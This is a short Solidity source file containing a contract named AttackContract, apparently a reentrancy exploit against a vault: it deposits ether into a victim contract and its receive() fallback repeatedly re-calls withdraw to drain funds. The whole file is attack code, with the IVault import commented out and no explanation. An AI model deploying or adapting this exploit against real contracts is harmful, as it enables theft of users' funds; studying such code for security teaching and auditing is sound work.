// SPDX-License-Identifier: GPL-3.0

pragma solidity 0.8.17;

// import "../";
contract AttackContract {

    address victim;

    constructor(address _victim) {
        victim = _victim;
    }

    function deposit() external payable {
        IVault(victim).deposit{value: msg.value}();
    }

    function withdraw() external {
        IVault(victim).withdraw();
    }

    receive() external payable {
        try IVault(victim).withdraw() {} catch {}
    }
}